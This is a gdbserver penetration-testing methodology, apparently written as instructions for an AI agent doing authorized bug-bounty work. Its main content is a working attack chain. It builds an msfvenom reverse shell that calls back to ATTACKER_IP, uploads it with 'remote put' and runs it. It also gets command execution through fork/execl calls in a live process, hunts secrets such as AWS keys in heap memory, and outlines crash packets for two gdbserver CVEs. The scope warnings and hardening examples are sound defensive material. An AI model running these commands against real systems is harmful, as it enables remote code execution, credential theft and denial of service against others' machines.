---
technology: "gdbserver (GNU remote debug server)"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1 (upstream-only new unit)
source: "rewritten from HackTricks (src/network-services-pentesting/pentesting-remote-gdbserver.md), CC BY-NC 4.0, accessed 2026-11-13; enrichment 2026-12-02 from primary sources (Rapid7 module DB, Red Hat/SUSE CVE pages, GNU GDB manual)"
status: upstream-only
last-refresh: 2026-12-02
provenance: "upstream-only: zero corpus evidence by design — methodology built from the upstream reference and primary sources. Verified 2026-11-13 against the GNU GDB manual: Server.html (no built-in security; connection = target access with gdbserver's account privileges; comm host:port with host ignored; --attach/--multi/--once; extended-remote persistence; monitor exit), Connecting.html (run supported only in extended-remote and selects 'set remote exec-file'; attach only in extended-remote; --multi defers program choice), File-Transfer.html (remote put/get/delete; not all targets support them). msfvenom flags grounded against the tools vault msfvenom note (PrependFork=True forks a child before the callback; -f elf output). Inferior-call variant described from the reference's public gdb-Python-command approach (fork/execl through GDB call) without reproducing the script wholesale. Companion overview: [[gdbserver|gdbserver]]. ENRICHMENT 2026-12-02 (expansion toward the FastAPI methodology standard): deepened each phase with expected outputs, decision points, and evidence-capture notes; added a protocol-fingerprint method, a deployment VULNERABLE/SECURE pair, noise/scope discipline, a verified CVE quick table, a coverage closeout, and a References trail. CORRECTION of a v1.0 statement: the claim 'No metasploit module is verified for this surface' was wrong and is retracted — exploit/multi/gdb/gdb_server_exec ('GDB Server Remote Payload Execution', Great rank, author joev, disclosed 2014-08-24, Linux/OSX/Unix, x86/x64/arm/aarch64) exists and is cited. Sources consulted 2026-12-02: Rapid7 module DB (exploit/multi/gdb/gdb_server_exec); Red Hat CVE pages — CVE-2026-121997 (gdbserver cmd_qtdpsrc QTDPsrc heap buffer overflow, CWE-122, unauthenticated native code execution, CVSS 8.1, no fixed release named, upstream patch) and CVE-2026-121996 (gdbserver gdb_parse_agent_expr heap disclosure + wild pointer, CWE-822, unauthenticated info leak + DoS, both reported by Pulkit Singh Singaria); SUSE CVE-2026-121997 (state Pending); GNU GDB manual Overview.html (RSP $data#checksum framing, 8-bit mod-256 checksum, +/- acknowledgments, minimum required g/G/m/M/? commands) and General-Query-Packets.html (qSupported feature negotiation, qAttached reply 1=attached / 0=created, qRcmd interpreter security note). CVE-2023-39128 (gdb/gdbserver use-after-free, USN-6842-1) is one line of prior context only. ExploitDB 50539 (GNU gdbserver 9.2 RCE) is a packaging of the by-design extended-remote exec flow, not a memory-corruption bug."
---

# gdbserver bug bounty methodology

Target model: a gdbserver listener on an operator-chosen TCP port, typically on a dev box, embedded target, or CI runner. End state: arbitrary process execution with the privileges of the account running gdbserver. There is nothing to brute force and nothing to bypass — identification is the only real phase. Caution: gdbserver is attached to live processes; kill/detach decisions on a production target are impact decisions.

**Audience and rules of engagement:** operators working under written authorization on an in-scope target. Everything below is single-connection, low-volume, and evidence-oriented. gdbserver's defining property — one TCP connection is full control of a live process — also makes it the easiest service in this vault to damage by accident. Read the **Noise and scope discipline** section (below, before the References) before you send a `run`, a memory write, or a crafted tracepoint packet at anything you did not stand up yourself.

## Triage table — where the money is

Two payoff families live here. The **by-design** family (rows with "none" or a mode gate) needs no vulnerability — every capability that makes a debugger useful is the exploit. The **memory-corruption** family (current-year CVEs) is reachable with only a protocol connection, before any debugging workflow. Prioritize by what the listener's mode and owning account allow, not by novelty: an attach to a root inferior beats a clever packet every time.

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| Listener identification | reachability | yes | protocol confirmation (`+`/`$` framing) — recon |
| Memory/register access via GDB | none | yes | secret recovery from the inferior — High |
| `remote put` + `run` chain | extended-remote (or --multi); target file-I/O support for put | yes | arbitrary process execution — Critical |
| Inferior-call execution (fork/execl) | extended-remote, live inferior, libc symbols loaded | yes | command execution — Critical |
| `--attach` to a root inferior | gdbserver already attached as root | yes | root — Critical |
| QTDPsrc heap overflow (CVE-2026-121997) | protocol reachability + tracepoint path | yes | native code execution in the gdbserver process — Critical |
| Agent-expr heap disclosure (CVE-2026-121996) | protocol reachability | yes | heap/ASLR leak + deterministic crash (DoS) — Medium–High |

## Phase 1 — identify the listener

```bash
# bare connect: gdbserver waits passively; a silent open port with no banner is typical.
# confirm by attaching a real GDB:
gdb -q -nx -ex 'target remote TARGET_IP:2345' -ex 'info registers' -ex quit
```

The remote protocol answers with `+` acknowledgments and `$packet#checksum` frames (`info registers` returning a register dump is conclusive). Expect no nmap service label — the port number is whatever a developer chose (the manual's examples use 2345; treat any unexplained listener on a dev segment as a candidate).

**Raw-protocol confirmation without launching a full GDB.** The GDB Remote Serial Protocol frames every packet as `$` + data + `#` + a two-hex-digit checksum (the 8-bit mod-256 sum of the bytes between `$` and `#`); the receiver answers `+` (received) or `-` (resend). The `?` packet — halt-reason query — is one of the five commands every stub must implement (`g`, `G`, `m`, `M`, `?`), and the checksum of a single `?` is the fixed constant `3f`, so `$?#3f` is a minimal well-formed probe:

```bash
# one packet: a real RSP stub ACKs '+' then returns a stop-reply frame
printf '$?#3f' | ncat --recv-only -w3 TARGET_IP 2345 | xxd | head
# expected: a leading '+' then a '$...#xx' frame (e.g. $S05#.., $T05..#.., or $W..#..)
# a port that never answers '+' to a well-formed packet is probably not gdbserver — record the negative.
```

**Capability capture (`qSupported`).** GDB opens every connection with a `qSupported` feature negotiation; the stub's reply is a free capability map. Let GDB do the checksum arithmetic and log the exchange:

```bash
gdb -q -nx -batch \
  -ex 'set debug remote 1' \
  -ex 'target remote TARGET_IP:2345' \
  -ex 'maintenance packet qAttached' 2>&1 \
  | grep -iE 'qSupported|multiprocess|vContSupported|qXfer|Tracepoint|QTDP'
```

Read three things out of the reply: **`multiprocess+`** advertises the multi-process / `--multi` workflow and is a strong signal the server will accept `run` (extended-remote behavior); its absence points to a plain attach-only session. **`qXfer:memory-map:read+` / `qXfer:features:read+`** mean you can pull the memory map and target description over the wire without disturbing the inferior. **Tracepoint features** (`ConditionalTracepoints`, `TracepointSource`, `QTDP`) tell you whether the tracepoint packet path — the CVE-2026-121997 surface — is live.

**`qAttached` tells you what you are holding.** The reply is `1` if gdbserver *attached* to a pre-existing process and `0` if it *created* one. A `1` over a root-owned inferior is the top-priority finding: you have inherited control of a process someone else started as root.

**Decision point — mode selects your next move.** `multiprocess+` / `run` available → the upload-and-run chain (Phase 2) is the shortest path to execution. Attach-only → go straight to memory-only recovery (Phase 4), which is also the quietest option on a production inferior. Either way, before acting, identify the owning account: `ps` the listener if you have any foothold, or infer it from the inferior's own `/proc/self` reads over the debug connection — the account is the ceiling on everything that follows.

**Evidence to capture:** the `printf '$?#3f'` response bytes (proves RSP); the `qSupported` reply string verbatim (proves capabilities and mode); the `qAttached` value and the owning account (proves impact ceiling); the listener's address:port and, where known, the inferior's PID and image. One connection is enough for all of it.

## Phase 2 — the upload-and-run chain (extended-remote)

Works when the server accepts `target extended-remote` and can start a program; `remote put` additionally requires the target's remote file-I/O support. Build a standalone ELF, transfer it, point the server at it, run:

```bash
# 1. payload: forked child survives the debugged process being killed on disconnect
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 PrependFork=true -f elf -o shell.elf
chmod +x shell.elf

# 2. on your host:
gdb -q shell.elf
(gdb) target extended-remote TARGET_IP:2345
(gdb) remote put shell.elf /tmp/shell.elf
(gdb) set remote exec-file /tmp/shell.elf
(gdb) run
# the ELF executes on the target with gdbserver's privileges; your listener catches it
```

**Precondition:** Phase 1 showed `run` / `multiprocess+` (extended-remote or `--multi`). Stand up the catch listener *first* so a successful `run` lands somewhere:

```bash
# on ATTACKER_IP, before you issue 'run'
nc -lvnp 4444
```

**Expected outputs at each step** (so you can tell success from a silent failure):
- `target extended-remote TARGET_IP:2345` → `Remote debugging using TARGET_IP:2345` (a plain `target remote` would instead refuse `run` later with `The "remote" target does not support "run"` — that is your mode check).
- `remote put shell.elf /tmp/shell.elf` → no error means the write succeeded; `Remote I/O error` or `Unknown remote qXfer reply` means file-I/O is unsupported on that target (go to Phase 3).
- `run` → the inferior starts; your `nc` listener prints `Connection received`. If `run` returns immediately with `During startup program exited`, the arch/libc did not match — rebuild.

Decision points: if `remote put` errors (unsupported on that target), write the payload with inferior calls instead (phase 3) or reuse a binary already on the box (`set remote exec-file /bin/bash` style) — the chain needs upload only if no suitable binary exists. Match architecture and libc (a target-built `file` on your side is unnecessary — symbols are optional; an executable to run is not).

**Why `PrependFork=true`.** gdbserver kills or detaches the inferior when the debug session ends; a payload that runs in-process dies with it. `PrependFork=true` forks a child before the callback fires, so the reverse shell survives disconnect. On a `--once` server (single session, then exit) this is the difference between a shell that lasts and one that vanishes when you detach.

**Metasploit alternative.** The manual chain above is the auditable, single-request path and is preferred for evidence. For completeness: Metasploit does carry a module for this surface — `exploit/multi/gdb/gdb_server_exec` ("GDB Server Remote Payload Execution", Great rank; Linux/OSX/Unix; x86/x64/arm/aarch64). It automates the same extended-remote execution. Note its documented stability flags are `crash-service-down` / `service-resource-loss` — it can take the inferior (and, on `--once`, the whole listener) down, so it is a lab/standup tool, not something to point at a production inferior. *(This corrects v1.0, which stated no Metasploit module was verified for this surface.)*

**Evidence to capture:** the `run`/`remote put` command transcript with GDB's own replies; the listener's `Connection received` line and the `id`/`hostname` output from the caught shell (proves execution and the owning account); the payload hash and the remote path you wrote, so cleanup is exact. Do not escalate or pivot from the shell beyond what the report needs.

## Phase 3 — execute through a live inferior (no file transfer)

When the server debugs a running process, GDB's function-call capability executes code inside it: resolve symbols (`fork`, `execl`, `open`, `write`, `lseek`, `read`, `close`, `malloc`, `free` after libc loads — run to a `main` breakpoint first), then drive the classic sequence through `call`:

```bash
gdb -q -nx
(gdb) target extended-remote TARGET_IP:2345
(gdb) set remote exec-file /bin/bash     # a known-good inferior, if restart is allowed
(gdb) break main
(gdb) run
(gdb) call (int)fork()
(gdb) ...                                  # in the child: execl("/bin/sh","sh","-c","COMMAND > /tmp/out 2>&1",0)
(gdb) ...                                  # then open/lseek/read the output file and printf it back
```

The reference implementation is a public gdb Python command (`rcmd`) that wraps the whole fork→`execl`→read-output dance behind one invocation; reproduce that flow rather than inventing packet surgery. Preconditions: a usable `/bin/sh`, permission to fork/exec, and symbols for the called functions — a stripped static binary makes `info address` fail, and with it this path.

**Expected outputs and checks:** `info address fork` should print a resolved address (`Symbol "fork" is ... at 0x...`); `No symbol "fork" in current context` means libc symbols are not loaded — continue the inferior until libc is mapped, or fall back to a `call`-by-address if you can locate the PLT. `call (int)fork()` returns the child PID in the parent and `0` in the child context; a non-negative return is your confirmation the call executed. The output-file read-back (`open`/`lseek`/`read`) is what turns blind execution into *captured* command output — without it you cannot prove the command ran.

**Decision point:** this path mutates a live process's state (it forks from, and runs code inside, the debugged program). On a production inferior that is an impact decision — prefer Phase 4 (memory-only) unless execution is explicitly in scope. On a lab inferior it is the clean no-upload route when `remote put` is unavailable.

**Evidence to capture:** the `info address` resolutions, the `call` return values, and the contents you read back from the output file (proves command execution with captured output). Record which process you called into and whether you left it running.

## Phase 4 — memory-only operations (when starting processes is too loud)

Before any execution: dump process memory and the environment. `x/s` on candidate pointers, `info proc mappings` equivalents via the remote protocol, and searching writable segments for keys, tokens, and credentials in the inferior's heap. On a database or auth service under debug, this alone is a critical finding with zero process churn.

This is the **lowest-footprint path and the one to default to on production**: register and memory reads change nothing in the inferior. Concrete sequence:

```bash
gdb -q -nx -ex 'target remote TARGET_IP:2345'
(gdb) info inferiors                 # confirms the attached process and PID
(gdb) info proc mappings             # the inferior's memory map (writable segments = heap/stack)
(gdb) info all-registers             # full register state — proof of access, and pointers to chase
(gdb) find /b 0x<heap_start>, 0x<heap_end>, 'A','K','I','A'   # e.g. hunt AWS-key prefixes in the heap
(gdb) x/s 0x<hit>                     # read the string at a hit
(gdb) x/64s $sp                      # stack strings: argv/env often carry secrets
```

**Expected outputs / checks:** `info proc mappings` printing a mapping table confirms read access to the address space; `find` prints the addresses of matches or `Pattern not found`; `x/s` renders the C string at an address. Where the target supports remote file I/O, `remote get /etc/<file> ./loot` pulls a file over the same connection — a focused, named read rather than a broad sweep.

**Evidence to capture:** the specific secret recovered (redacted to the minimum that proves it — e.g. the first/last four characters of a key), the address it was read from, and the `info inferiors`/`info proc` lines that prove it came from *this* inferior. Read only what the proof needs; the point of this path is a critical finding with zero process churn and no exfiltration beyond the PoC.

## Phase 4b — memory-corruption packets (current-year CVEs)

Distinct from everything above: two 2026 advisories are memory-corruption bugs in gdbserver's own packet parsers, reachable over the debug connection without the extended-remote run flow, file-I/O support, or a live inferior to call into — only protocol reachability (Phase 1). They are relevant where the by-design chain is blocked (attach-only, no file I/O, stripped target) but the port still speaks RSP.

- **CVE-2026-121997 — QTDPsrc heap buffer overflow (CWE-122, CVSS 8.1, unauthenticated).** A tracepoint-source (`QTDPsrc`) packet whose declared source length disagrees with its actual data drives `hex2bin` past the heap buffer in `cmd_qtdpsrc`. Impact: DoS *and* native code execution in the gdbserver process (i.e. with the owning account's privileges — the same ceiling as the by-design path, but via memory corruption). Red Hat lists no fixed release and no mitigation beyond an upstream patch; treat any reachable, unpatched gdbserver on the tracepoint path as exposed. Reaching it requires emitting raw tracepoint packets, not the GDB CLI's normal flow — a custom RSP client or a tracepoint-setup sequence.
- **CVE-2026-121996 — agent-expression parser heap disclosure (CWE-822, unauthenticated).** `gdb_parse_agent_expr` advances by a declared length that can exceed the actual payload, so a crafted agent-expression packet reads uninitialized heap (leaking addresses useful for defeating ASLR) and can deterministically crash the server.

**Scope discipline is mandatory here.** These corrupt or crash a live service process. A crash on a production inferior is a denial of service you caused. Do **not** fire a corruption payload at a production target to "confirm" the version — confirm the version instead (Phase 1 `qSupported`, build strings, distro package version) and report the exposure on that basis. Live-fire these only against a target you stood up for the test, and gate it explicitly in your rules of engagement.

**Evidence to capture:** the version/build evidence that establishes the target is in the affected range (package version, `qSupported` tells, or a banner from an owned rebuild), plus — only in an authorized lab — the crash or leak artifact. The report's PoC should lean on version-plus-reachability, not on crashing someone's service.

## Phase 5 — close out safely

```text
(gdb) detach            # leave the inferior running — the polite exit
(gdb) monitor exit      # terminate gdbserver itself (extended-remote only)
```

Only you can judge whether killing the debugged process is acceptable; default to `detach`. `monitor exit` ends gdbserver itself — use it only when shutting the listener down is in scope (on a `--multi`/persistent server it closes the service for everyone). If you wrote a payload with `remote put`, delete it (`remote delete /tmp/shell.elf`) and record that you did. Report the listener (port, owning account, inferior process) — the fix is bind-to-loopback/SSH-tunnel plus never shipping debug listeners to shared networks.

**Cleanup checklist before you disconnect:** `detach` any inferior you attached to (don't leave it stopped under a dead session); remove any payload you uploaded; note any breakpoints/tracepoints you set and clear them; confirm the service is in the state you found it. On a production target, "left it running, changed nothing" is part of the finding.

## Deployment failure modes — VULNERABLE / SECURE

The code-level surface for gdbserver is the *invocation*: how a developer or an init system launches it. The dangerous forms bind to a routable interface and/or run privileged; the safe forms keep the debug channel local and unprivileged.

```bash
# VULNERABLE — binds all interfaces, no transport security, inherits the caller's (often root) account
gdbserver 0.0.0.0:2345 ./victim            # reachable from the whole segment
gdbserver --multi 0.0.0.0:2345             # persistent, accepts 'run' for any program
sudo gdbserver :2345 --attach $(pidof authd)   # attaches a privileged process to an open port

# SECURE — bind to loopback only; reach it over SSH; drop to an unprivileged account; single-shot
gdbserver --once localhost:2345 ./victim   # loopback only, exits after one session
# then from the client, forward the port over an authenticated channel:
#   ssh -L 2345:localhost:2345 user@devhost
# run the debug target as a low-privilege user, never root, and never leave the session attached
```

gdbserver has no built-in authentication or encryption — the GNU manual states a connection grants target access with the privileges of the account running gdbserver — so the only controls are *where it listens* and *as whom*. `localhost`-bound + SSH-forwarded + unprivileged + `--once` removes the network exposure, the plaintext channel, the privilege ceiling, and the persistence in one move. Any listener reachable off-box is the finding regardless of what it is debugging.

## Noise and scope discipline

What **not** to do at volume, because this service breaks loudly:

- **Do not send corruption/crash payloads (Phase 4b) at production.** A crash is a DoS you caused. Confirm affected versions by *reading* (Phase 1 `qSupported`, package versions, build strings), not by triggering the bug.
- **Do not `run`/`call`/write memory on a production inferior unless execution is explicitly in scope.** Register and memory *reads* (Phase 4) are non-destructive and almost always sufficient to prove impact; prefer them. A memory write into a live auth or database process can corrupt its state.
- **One connection, one purpose.** There is no login to brute-force and nothing to fuzz — repeated connects and packet floods only risk destabilizing the inferior and add nothing. The whole methodology is a handful of single-connection steps.
- **Don't exfiltrate beyond the PoC.** `find`/`x/s` the one secret that proves the finding; don't dump the whole heap or pull files you don't need. Redact recovered secrets in the report.
- **Leave it as you found it.** Detach, remove uploads, clear breakpoints. Never issue `monitor exit` as a reflex — shutting the service is a state change.

## Tool mapping (in prose)

GDB itself is the client (target remote / extended-remote, remote put, set remote exec-file, call, detach, monitor exit); msfvenom produces the standalone ELF (`-f elf`, `PrependFork=true` to survive process kill); netcat plus the usual listeners catch callbacks. Metasploit does ship a module for this surface — `exploit/multi/gdb/gdb_server_exec` ("GDB Server Remote Payload Execution", Great rank) — which automates the extended-remote execution; its stability flags (`crash-service-down`, `service-resource-loss`) mark it as a lab/standup tool rather than something to run against a production inferior, and the manual chain remains preferred for clean, auditable evidence. Bug classes: CWE-306 (no authentication on a process-control service), CWE-668 (resource exposure — debug listeners on routable networks), CWE-732 (gdbserver running as a privileged account); plus the current-year memory-corruption classes CWE-122 (heap overflow, CVE-2026-121997) and CWE-822 (untrusted pointer dereference, CVE-2026-121996).

## Known CVE quick table (verified)

The core finding on this service needs no CVE — exposure is the documented design, and that is where the payouts are. The rows below matter only as *additional* primitives when the by-design chain is blocked, or as the reason a patched-but-reachable listener is still a report.

| Component | CVE | Class | Problem (attacker view) | Fix status |
|---|---|---|---|---|
| gdbserver | CVE-2026-121997 | Heap overflow (CWE-122) | `QTDPsrc` tracepoint-source packet with declared/actual length mismatch overflows the heap in `cmd_qtdpsrc` via `hex2bin` → DoS **and** native code execution, unauthenticated; CVSS 8.1 | No fixed release named by Red Hat; upstream patch, no mitigation — reachable+unpatched = exposed |
| gdbserver | CVE-2026-121996 | Untrusted pointer deref (CWE-822) | `gdb_parse_agent_expr` advances by an untrusted declared length → reads uninitialized heap (ASLR-defeating leak) + deterministic crash, unauthenticated | Upstream patch; no mitigation |
| gdb / gdbserver | CVE-2023-39128 | Use-after-free | Prior-context only: a crafted debug object could DoS and possibly execute code; shipped in distro updates (e.g. USN-6842-1) — one line of history, not a live 2026 technique | Patched in distro updates |

The 2026 rows are the live ones; confirm the target's version from `qSupported` tells, the ELF/build strings, or the distro package version before asserting affectedness — and never by triggering the bug on a target you did not stand up (see Noise and scope discipline). ExploitDB 50539 ("GNU gdbserver 9.2 RCE") is a packaged form of the by-design extended-remote exec flow (Phase 2), not a memory-corruption bug — useful as a public PoC reference, not as evidence of a distinct vulnerability.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. For each, record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The port speaks the GDB Remote Serial Protocol | a well-formed `$?#3f` packet draws no `+` ack and no `$...#` frame (Phase 1) — it is not gdbserver |
| The server will start a process (`run`) | `qSupported` lacks `multiprocess+` and a `target remote` session refuses `run` — attach-only, no upload-and-run path |
| A connection yields code execution | neither upload-and-run, inferior-call, nor a reachable memory-corruption path is available, and the inferior is unprivileged |
| Secrets are recoverable from the inferior without execution | `find`/`x/s` across writable segments surface no credentials, keys, or tokens (Phase 4) |
| The owning account is privileged | the listener and its inferior run as an unprivileged, sandboxed account — no `--attach` to a root process |
| The listener is reachable off-box | it binds `localhost` only and is reachable solely over an authenticated channel (SSH forward) — no network exposure |
| The target is in an affected CVE range | version evidence (package/build/`qSupported`) places it on a patched release |

The claim you can rarely close from outside: whether a reachable listener was *meant* to be reachable. Name the exposure as a deployment property — bound to a routable interface, no transport auth — and let the owner confirm intent.

## References

- GNU GDB manual — Remote Protocol Overview (RSP `$data#checksum` framing, 8-bit mod-256 checksum, `+`/`-` acknowledgments, minimum required `g`/`G`/`m`/`M`/`?` commands) — https://sourceware.org/gdb/current/onlinedocs/gdb.html/Overview.html
- GNU GDB manual — General Query Packets (`qSupported` feature negotiation, `qAttached` reply `1`=attached/`0`=created, `qRcmd` interpreter security note) — https://sourceware.org/gdb/current/onlinedocs/gdb.html/General-Query-Packets.html
- GNU GDB manual — Server (gdbserver has no built-in security; connection grants target access with the owning account's privileges; `--attach`/`--multi`/`--once`; `monitor exit`) — https://sourceware.org/gdb/current/onlinedocs/gdb.html/Server.html
- GNU GDB manual — Connecting (`target remote` vs `extended-remote`; `run`/`attach` only in extended-remote; `set remote exec-file`) — https://sourceware.org/gdb/current/onlinedocs/gdb.html/Connecting.html
- GNU GDB manual — File Transfer (`remote put`/`get`/`delete`; "not all remote targets support these commands") — https://sourceware.org/gdb/current/onlinedocs/gdb.html/File-Transfer.html
- Red Hat — CVE-2026-121997 (gdbserver `cmd_qtdpsrc` QTDPsrc heap buffer overflow, CWE-122, unauthenticated native code execution, CVSS 8.1, no fixed release named) — https://access.redhat.com/security/cve/CVE-2026-121997
- SUSE — CVE-2026-121997 (state: Pending) — https://www.suse.com/security/cve/CVE-2026-121997/
- Red Hat — CVE-2026-121996 (gdbserver `gdb_parse_agent_expr` heap disclosure + wild pointer, CWE-822, unauthenticated info leak + DoS) — https://access.redhat.com/security/cve/CVE-2026-121996
- Ubuntu Security Notice USN-6842-1 (gdb/gdbserver vulnerabilities incl. CVE-2023-39128 use-after-free) — https://www.cloudfoundry.org/blog/usn-6842-1-gdb-vulnerabilities/
- Rapid7 module DB — `exploit/multi/gdb/gdb_server_exec` ("GDB Server Remote Payload Execution", Great rank; Linux/OSX/Unix; x86/x64/arm/aarch64) — https://www.rapid7.com/db/modules/exploit/multi/gdb/gdb_server_exec/
- Exploit-DB 50539 — "GNU gdbserver 9.2 Remote Command Execution" (public PoC of the by-design extended-remote exec flow) — https://www.exploit-db.com/exploits/50539
- gdbserver(1) man page — https://man7.org/linux/man-pages/man1/gdbserver.1.html
